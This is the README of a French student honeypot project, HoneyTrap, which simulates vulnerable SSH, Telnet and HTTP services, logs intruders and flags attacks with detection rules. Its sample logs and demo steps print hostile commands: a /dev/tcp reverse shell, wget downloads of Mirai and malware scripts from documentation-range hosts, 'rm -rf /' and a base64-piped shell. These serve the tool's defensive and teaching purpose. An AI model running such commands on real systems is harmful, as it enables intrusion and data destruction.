# 🍯 HoneyTrap — Honeypot TCP interactif

> Outil de sécurité réseau n°14 — Projet de cybersécurité
> **Institut Supérieur d'Informatique (ISI) — Université de Tunis El Manar**
>
> **Équipe :** Imen Alouani · Molka Ben Sdira · Yasmine Labassi

HoneyTrap est un **pot de miel** (*honeypot*) écrit en Python. Il se fait passer pour un
serveur Linux vulnérable (SSH, Telnet ou HTTP), laisse l'attaquant « entrer » dans un
**faux shell**, puis enregistre **toute son activité** : adresse IP, ports, horodatage,
identifiants testés, commandes tapées, fichiers qu'il essaie de télécharger. Une console
stylée (librairie `rich`) affiche les intrusions **en temps réel**, et un rapport
d'incidents HTML + JSON est produit à l'arrêt.

> ⚠️ **Outil défensif et pédagogique.** À exécuter uniquement sur votre propre machine ou
> sur un réseau de test pour lequel vous avez une autorisation explicite (voir
> [Note éthique](#-note-éthique)).

---

## Sommaire

1. [Fonctionnalités](#-fonctionnalités)
2. [Architecture](#-architecture)
3. [Installation](#-installation)
4. [Utilisation](#-utilisation)
5. [Démonstration pas à pas (captures d'écran)](#-démonstration-pas-à-pas)
6. [Fichiers générés](#-fichiers-générés)
7. [Règles de détection](#-règles-de-détection)
8. [Sécurité du honeypot lui-même](#-sécurité-du-honeypot-lui-même)
9. [Tests automatiques](#-tests-automatiques) · [Dépannage](#-dépannage)
10. [Note éthique](#-note-éthique)

---

## ✨ Fonctionnalités

| Catégorie | Détail |
|---|---|
| **Serveur TCP** | Écoute sur un ou plusieurs ports configurables (`--port 2222 2323 8080`) |
| **Services simulés** | **SSH** : vrai protocole SSH chiffré (paramiko : échange de clés, chiffrement, mot de passe, shell, `ssh hote commande`) qui se présente comme `OpenSSH_8.2p1 Ubuntu`, plus un mode texte pour les clients TCP bruts · **Telnet** (login Ubuntu 20.04, négociation Telnet RFC 854) · **HTTP** (Apache 2.4.41 avec fausse console d'administration) |
| **Ports** | Si un port est occupé par un autre programme, le service démarre automatiquement sur le port libre suivant (avertissement affiché, `--strict-ports` pour l'interdire) ; les ports réels sont écrits dans `logs/ports_actifs.json`, que le simulateur lit tout seul |
| **Mots de passe** | Masqués par défaut partout (`****** #3f9a1c2e` : longueur + empreinte HMAC) ; `--show-passwords` pour les garder en clair |
| **Faux shell crédible** | Plus de 70 commandes Linux simulées (`ls`, `cat`, `uname`, `ps`, `wget`, `sudo`…), faux système de fichiers propre à chaque session, message d'accueil Ubuntu, invite `root@srv-prod-01:~#` |
| **Appâts (honeytokens)** | Faux fichiers `notes.txt`, `config.php`, `backup.sh`, `/.env` contenant de faux mots de passe : leur lecture déclenche une alerte |
| **Multithreading** | Un thread par attaquant, sémaphore limitant les sessions simultanées (`--max-sessions`) |
| **Journalisation** | Chaque événement dans `honeypot.log` (lisible) **et** `honeypot_events.jsonl` (JSON) |
| **Détection par signatures** | 24 règles : reverse shell, malware, botnet Mirai, crypto-minage, élévation de privilèges, persistance, effacement de traces, force brute, injection SQL, XSS, Log4Shell, Shellshock… |
| **Détection comportementale** | 8 détecteurs d'anomalies sans regex : rafale de connexions, balayage multi-services, pulvérisation d'identifiants, saisie trop rapide (bot), rythme trop régulier (script), commande obfusquée (entropie de Shannon), chaîne d'attaque (≥ 3 phases), session statistiquement atypique |
| **Score de menace** | Chaque session reçoit un score (Faible → Critique) selon la gravité des alertes |
| **Console stylée** | Bannière ASCII avec les noms de l'équipe, tableau de bord temps réel : attaquants, top IP, top commandes, top identifiants, alertes par gravité, flux d'événements, **bandeau rouge clignotant** à chaque alerte |
| **Rapports** | Rapport d'incidents **HTML** (fond blanc, titres colorés) + **JSON**, générés à l'arrêt ou depuis un journal existant (`--report-from`) |
| **IOC** | Les URL de malwares demandées par l'attaquant sont collectées (jamais téléchargées) et affichées « désamorcées » (`hxxp://198[.]51[.]100[.]23/…`) |
| **Ligne de commande** | `argparse` : `--port`, `--service`, `--output`, `--all`, `--host`, `--duration`, `--no-live`… |

---

## 🏗 Architecture

```
                         ┌──────────────────────────────────────────────┐
  Attaquant ──TCP──►     │ ServeurHoneypot  (1 thread d'écoute / port)  │
  (ssh/telnet/http)      │        │  accept() → 1 thread / attaquant    │
                         │        ▼                                     │
                         │ ConnexionClient  (lecture lignes, Telnet IAC,│
                         │        │          requêtes HTTP, limites)    │
                         │        ▼                                     │
                         │ ServiceSSH / ServiceTelnet / ServiceHTTP     │
                         │        │  login → ShellSimule (faux bash)    │
                         │        ▼                                     │
                         │ Moniteur ──► DetecteurMenaces (regex)        │
                         │   │  │  └──► Journal (.log + .jsonl)         │
                         │   │  └─────► Statistiques (thread-safe)      │
                         │   ▼                                          │
                         │ TableauDeBord (rich.live)  GenerateurRapport │
                         └──────────────────────────────────────────────┘
```

| Classe | Rôle |
|---|---|
| `DetecteurMenaces` | Applique les règles regex aux commandes et requêtes |
| `Session` | Données d'une intrusion (IP, identifiants, commandes, alertes, IOC, score) |
| `Journal` | Écrit les logs texte et JSON (verrou pour l'accès concurrent) |
| `Moniteur` | Point central : reçoit les événements, met à jour les statistiques, notifie la console |
| `ConnexionClient` | Gère la socket : lignes, retour arrière, protocole Telnet, écho, HTTP, anti-abus |
| `ShellSimule` | Faux bash Ubuntu et faux système de fichiers |
| `ServiceSSH`, `ServiceTelnet`, `ServiceHTTP` | Les trois services simulés (héritent de `ServiceSimule`) |
| `ServeurHoneypot` | Écoute multi-ports, un thread par client, arrêt propre |
| `TableauDeBord` | Console temps réel (`rich.live.Live`) |
| `GenerateurRapport` | Rapport d'incidents HTML + JSON |

---

## 📦 Installation

Prérequis : **Python 3.8+** (testé avec Python 3.10 et 3.13 sous Windows 11).

```bash
cd projet_securite_honeypot
```

```bash
python -m venv .venv
```

Activer l'environnement virtuel — Windows (PowerShell) :

```bash
.venv\Scripts\Activate.ps1
```

Linux / macOS :

```bash
source .venv/bin/activate
```

Installer la dépendance :

```bash
pip install -r requirements.txt
```

Vérifier :

```bash
python honeypot.py --version
```

---

## 🚀 Utilisation

```bash
python honeypot.py                                   # SSH simulé sur le port 2222
python honeypot.py --port 2323 --service telnet      # Telnet simulé sur 2323
python honeypot.py -p 2222 2323 8080 -s ssh telnet http
python honeypot.py --all                             # SSH:2222 + Telnet:2323 + HTTP:8080
python honeypot.py --all --output resultats --duration 300
python honeypot.py --report-from logs/honeypot_events.jsonl
```

| Option | Rôle | Défaut |
|---|---|---|
| `-p`, `--port PORT…` | Port(s) d'écoute | 2222 (ssh), 2323 (telnet), 8080 (http) |
| `-s`, `--service SERVICE…` | `ssh`, `telnet` ou `http` (un par port, ou un seul pour tous) | `ssh` |
| `-a`, `--all` | Lance les trois services sur leurs ports par défaut | — |
| `-o`, `--output DOSSIER` | Dossier des journaux et rapports | `logs` |
| `--host ADRESSE` | Interface d'écoute (`0.0.0.0` = tout le réseau, **réseau de test uniquement**) | `127.0.0.1` |
| `--hostname NOM` | Nom du faux serveur affiché à l'attaquant | `srv-prod-01` |
| `--accept-after N` | Tentative de login à partir de laquelle l'accès est accordé | `3` |
| `--max-sessions N` | Sessions simultanées maximum | `50` |
| `--duration S` | Arrêt automatique après S secondes | (Ctrl+C) |
| `--no-live` | Affichage ligne par ligne au lieu du tableau de bord | — |
| `--strict-ports` | Échouer au lieu de changer de port si un port est occupé | repli automatique |
| `--show-passwords` | Enregistrer les mots de passe capturés en clair | masqués |
| `--report-from FICHIER` | Génère seulement le rapport depuis un journal `.jsonl` | — |

**Politique de connexion :** un mot de passe faible (`123456`, `admin`, `root`, `toor`…) est
accepté immédiatement ; sinon les premières tentatives sont refusées (« Login incorrect »)
et la 3ᵉ est acceptée. Le service paraît ainsi réaliste tout en laissant entrer
l'attaquant pour observer ce qu'il fait.

**Arrêt :** `Ctrl+C` ferme proprement les sessions, génère le rapport HTML + JSON et
affiche un bilan.

---

## 🎬 Démonstration pas à pas

> Conseil pour les captures : agrandissez le terminal (plein écran `F11` dans Windows
> Terminal, idéalement ≥ 140 colonnes × 40 lignes). Le tableau de bord s'adapte à la taille.

### Étape 1 — Lancer le honeypot (terminal n°1)

```bash
python honeypot.py --all
```

📸 **Capture 1** : bannière d'accueil (noms de l'équipe, note éthique, ports en écoute).
Après 2 secondes, le **tableau de bord temps réel** s'affiche.

### Étape 2 — Simuler 5 attaquants simultanés (terminal n°2)

Ouvrez un **second** terminal dans le même dossier :

```bash
python simulateur_attaquant.py --vitesse 2
```

Cinq attaquants se connectent **en même temps** (preuve du multithreading), chacun avec
une adresse IP différente (127.0.0.2 à 127.0.0.6, adresses de bouclage locales) :

| Attaquant | Service | Comportement |
|---|---|---|
| Bot Mirai (127.0.0.2) | Telnet | Force brute, `busybox`, téléchargement de `mirai.x86` |
| Intrus (127.0.0.3) | SSH | Reconnaissance, `sudo su`, lecture de `notes.txt` et `/etc/shadow`, clé SSH ajoutée, `history -c` |
| Crypto-mineur (127.0.0.4) | SSH | `curl … \| bash`, installation de XMRig |
| Scanner web (127.0.0.5) | HTTP | Nikto, sqlmap, `/.env`, `../../etc/passwd`, XSS, Shellshock, Log4Shell, login admin |
| Saboteur (127.0.0.6) | Telnet | Reverse shell, `unset HISTFILE`, `iptables -F`, `rm -rf /` |

📸 **Capture 2** : tableau de bord avec les attaquants, les statistiques et le **bandeau
rouge d'alerte**. 📸 **Capture 3** : le terminal du simulateur (côté attaquant).

`--vitesse 2` ralentit la simulation pour avoir le temps de faire les captures
(`--vitesse 3` encore plus lent). Un seul scénario : `--scenario intrus`.

### Étape 3 — Jouer soi-même l'attaquant (optionnel, très parlant en soutenance)

Windows n'a pas de client telnet par défaut : le simulateur fournit un client interactif.

```bash
python simulateur_attaquant.py --interactif --port 2222 --ip-source 127.0.0.9
```

Tapez par exemple : `root` puis `123456` (mot de passe faible → accès accordé), puis :

```
whoami
uname -a
ls -la /root
cat /root/notes.txt
wget http://198.51.100.7/malware.sh
sudo rm -rf /
exit
```

📸 **Capture 4** : la session de l'attaquant (faux shell Ubuntu) à côté du tableau de bord
qui affiche chaque commande et les alertes en rouge.

Autres façons de se connecter :
- **PuTTY** : type de connexion *Raw*, hôte `127.0.0.1`, port `2222` ou `2323`.
- **Client telnet Windows** (à activer une fois, en administrateur) :
  `dism /online /Enable-Feature /FeatureName:TelnetClient`, puis `telnet 127.0.0.1 2323`.
- **Vrai client SSH** (chiffré) : `ssh -p 2222 root@127.0.0.1`, mot de passe `123456`.
  La connexion est réellement chiffrée et vous arrivez dans le faux shell. Au premier
  contact, `ssh` demande d'accepter l'empreinte de la clé du serveur (`yes`) ; cette clé est
  créée une seule fois dans `logs/ssh_host_rsa_key`. Une commande directe fonctionne aussi :
  `ssh -p 2222 root@127.0.0.1 "uname -a"`.

### Étape 4 — Le faux site web dans le navigateur

Ouvrez <http://127.0.0.1:8080> : une « Console d'administration » s'affiche. Saisissez
n'importe quel identifiant / mot de passe : ils sont capturés et apparaissent dans le
tableau de bord (colonne « Identifiants les plus testés »). Testez aussi
<http://127.0.0.1:8080/robots.txt> et <http://127.0.0.1:8080/.env>.

📸 **Capture 5** : la fausse page de connexion.

### Étape 5 — Arrêter et ouvrir le rapport

Dans le terminal n°1, appuyez sur **Ctrl+C**. Le bilan s'affiche avec le chemin des
fichiers générés. Ouvrez le dossier `logs` puis double-cliquez sur le fichier
`rapport_incidents_….html` :

```bash
explorer logs
```

(sous Linux : `xdg-open logs/`)

📸 **Capture 6** : bilan dans la console. 📸 **Capture 7** : rapport HTML (synthèse,
alertes, top IP, détail des sessions avec transcription des commandes).

---

## 📁 Fichiers générés

Tout est écrit dans le dossier `--output` (par défaut `logs/`) :

| Fichier | Contenu |
|---|---|
| `honeypot.log` | Une ligne lisible par événement |
| `honeypot_events.jsonl` | Un objet JSON par ligne (exploitable par `jq`, pandas, un SIEM…) |
| `rapport_incidents_AAAAMMJJ_HHMMSS.html` | Rapport d'incidents illustré |
| `rapport_incidents_AAAAMMJJ_HHMMSS.json` | Mêmes données au format JSON |

Exemple de ligne de `honeypot.log` :

```
2026-11-11T13:14:20 | CRITIQUE | alerte      | 127.0.0.6:52101 -> telnet:2323 [9f3ab1c2] | Reverse shell — Ouverture d'un shell inversé vers la machine de l'attaquant ← « bash -i >& /dev/tcp/203.0.113.66/4444 0>&1 »
```

Exemple d'événement JSON :

```json
{"horodatage": "2026-11-11T13:14:18", "type": "commande", "gravite": "INFO",
 "message": "$ wget http://198.51.100.23/bins/mirai.x86", "session_id": "6a402530",
 "ip_source": "127.0.0.2", "port_source": 52070, "port_honeypot": 2323,
 "service": "telnet", "commande": "wget http://198.51.100.23/bins/mirai.x86"}
```

À la fin de chaque session, un événement `deconnexion` contient le **résumé complet** de la
session (identifiants, commandes, alertes, IOC, score) : c'est ce qui permet de regénérer
un rapport avec `--report-from`.

---

## 🛡 Règles de détection

| Gravité (poids) | Règles |
|---|---|
| **Critique** (8) | Reverse shell · Exécution de code distant (`curl \| sh`) · Destruction (`rm -rf /`, `mkfs`, fork bomb) · Crypto-minage · Botnet IoT (Mirai…) · Log4Shell · Shellshock |
| **Élevée** (4) | Téléchargement de charge · Élévation de privilèges · Persistance (clé SSH, cron, utilisateur) · Vol d'identifiants (`/etc/shadow`, clés) · Effacement de traces · Désactivation des défenses · Force brute (≥ 3 échecs) · Injection SQL · Traversée de répertoires · Injection de commande |
| **Moyenne** (2) | Outil offensif (nmap, hydra…) · Préparation d'exécution (`chmod +x`, `./binaire`) · Fichier leurre consulté · XSS · Recherche de fichiers sensibles · Scanner web (User-Agent) |
| **Faible** (1) | Reconnaissance système (`uname -a`, `whoami`, `cat /etc/passwd`…) |

Score de session : **Faible** < 2 ≤ **Modéré** < 6 ≤ **Élevé** < 12 ≤ **Critique**.
Une même règle n'alerte qu'une fois par session (anti-bruit). Les requêtes HTTP sont
décodées deux fois (`%252e` → `%2e` → `.`) avant analyse, pour déjouer les encodages.

### Détection comportementale (classe `AnalyseurComportemental`)

Les signatures ne reconnaissent que des attaques connues. Ces détecteurs mesurent le
**comportement** et repèrent aussi des attaques inconnues ou déguisées :

| Détecteur | Mesure | Gravité |
|---|---|---|
| Rafale de connexions | ≥ 10 connexions de la même IP en 60 s | Moyenne |
| Balayage multi-services | la même IP sonde ≥ 2 services en 5 min | Moyenne |
| Pulvérisation d'identifiants | ≥ 5 noms d'utilisateur différents depuis une IP | Élevée |
| Saisie automatisée | 5 commandes en moins de 2 s (aucun humain ne tape si vite) | Moyenne |
| Rythme mécanique | intervalles entre commandes trop réguliers (coefficient de variation < 15 %) | Moyenne |
| Commande obfusquée | fragment ≥ 24 caractères d'entropie de Shannon ≥ 4,5 bits (base64, hex) | Élevée |
| Chaîne d'attaque | la session couvre ≥ 3 phases : reconnaissance, accès, installation, persistance, action | Élevée |
| Session atypique | nombre de commandes > moyenne + 3 écarts-types des sessions précédentes | Moyenne |

Exemple : `echo YmFzaCAtaSA+JiAv… | base64 -d | bash` cache un reverse shell qu'aucune
regex ne voit ; le détecteur d'entropie le signale (vérifié par les tests).

---

## 🔒 Sécurité du honeypot lui-même

Un honeypot est exposé à des attaquants : il ne doit pas devenir lui-même une faille.

- **Aucune exécution réelle** : le shell est entièrement simulé en Python, aucune commande
  n'est passée au système (pas de `subprocess`, pas d'`os.system`).
- **Aucun téléchargement** : `wget`/`curl` affichent une fausse progression ; l'URL est
  seulement enregistrée comme IOC.
- **Écoute locale par défaut** (`127.0.0.1`) : l'exposition au réseau est un choix explicite.
- **Limites anti-abus** : 4 Ko par ligne, 1 Mo par session, 300 s d'inactivité, 64 Ko par
  requête HTTP, nombre de sessions simultanées limité.
- **Pas d'injection dans la console** : les caractères de contrôle (séquences ANSI) sont
  neutralisés et les données de l'attaquant ne sont jamais interprétées comme du balisage
  `rich`.
- **Pas de XSS dans le rapport** : tout est échappé avec `html.escape` ; les URL
  malveillantes sont désamorcées (`hxxp`, `[.]`) et non cliquables.
- **Faux secrets uniquement** : les mots de passe des fichiers appâts sont inventés.
- **Mots de passe capturés masqués** : le mot de passe en clair n'est jamais écrit (session,
  journaux, console, rapports, formulaires HTTP, paramètres d'URL `?password=…`, corps JSON,
  y compris avec un nom de champ encodé comme `pass%77ord`). Seuls sa longueur et une empreinte HMAC-SHA256
  (clé aléatoire par exécution, donc non réversible par dictionnaire) sont conservés, ce qui
  suffit à voir qu'un même mot de passe est réutilisé.
- **URL de démonstration** : le simulateur n'utilise que des plages réservées à la
  documentation (RFC 5737 : `198.51.100.0/24`, `203.0.113.0/24`).

---

## ✅ Tests automatiques

Le dossier `tests/` contient 55 tests qui démarrent de **vrais** honeypots sur des ports
libres et s'y connectent avec de vrais clients (sockets, client SSH paramiko, client OpenSSH
du système, simulateur) : Telnet, HTTP, SSH chiffré, conflits de ports et libération du port
à l'arrêt, masquage des mots de passe, détection comportementale, rafraîchissement du
tableau de bord, fonctionnement sans paramiko, bout en bout. Ils fonctionnent sous Windows,
Linux et macOS (le client OpenSSH est cherché automatiquement).

Le chiffrement SSH est vérifié **indépendamment du serveur** : un relais TCP enregistre les
octets réellement échangés et le test vérifie que ni le mot de passe, ni les commandes, ni
leurs réponses n'y apparaissent ; le client OpenSSH confirme l'algorithme négocié dans sa
propre sortie de diagnostic (`-vv`) et le client compare la clé reçue au fichier de clé.

```bash
python -m unittest -v tests.test_honeypot
```

---

## 🧰 Dépannage

| Problème | Solution |
|---|---|
| `⚠ Port 8080 occupé : service HTTP démarré sur le port 8081` | Normal : un autre programme utilise le port, le honeypot a pris le suivant. Le simulateur suit automatiquement ; dans le navigateur, utilisez le nouveau port. Pour savoir qui occupe le port : `Get-NetTCPConnection -LocalPort 8080` (PowerShell) |
| `Port … indisponible` (avec `--strict-ports`) | Libérez le port ou choisissez-en d'autres : `python honeypot.py -p 3222 3323 9080 -s ssh telnet http` |
| `ssh` affiche `REMOTE HOST IDENTIFICATION HAS CHANGED` | La clé du honeypot a changé (dossier `logs` supprimé) : `ssh-keygen -R "[127.0.0.1]:2222"` |
| Le tableau de bord est tronqué | Agrandissez la fenêtre du terminal ou utilisez `--no-live` |
| Caractères bizarres / cadres cassés | Utilisez **Windows Terminal** (installé par défaut sous Windows 11) plutôt que l'ancienne console |
| `ModuleNotFoundError: rich` | `pip install -r requirements.txt` dans l'environnement virtuel activé |
| Le pare-feu Windows demande une autorisation | Normal si vous utilisez `--host 0.0.0.0` ; refusez pour rester en local |

---

## ⚖ Note éthique

HoneyTrap est un outil **défensif** : il n'attaque personne, il observe ceux qui
l'attaquent. Son utilisation reste encadrée :

- ne l'exécutez que sur **votre propre machine** ou sur un **réseau de test autorisé** ;
- n'exposez pas le honeypot sur Internet ou sur un réseau d'entreprise / universitaire
  sans **autorisation écrite** de l'administrateur ;
- les journaux contiennent des adresses IP (données personnelles au sens du RGPD et de la
  loi tunisienne n°2004-63) : conservez-les de façon sécurisée et supprimez-les après
  l'exercice ;
- le simulateur d'attaquants ne doit être dirigé que vers **votre** honeypot.

---

*Projet réalisé par **Imen Alouani**, **Molka Ben Sdira** et **Yasmine Labassi** — ISI,
Université de Tunis El Manar — avec l'assistance d'une IA (voir
[`prompt_engineering.pdf`](prompt_engineering.pdf)).*
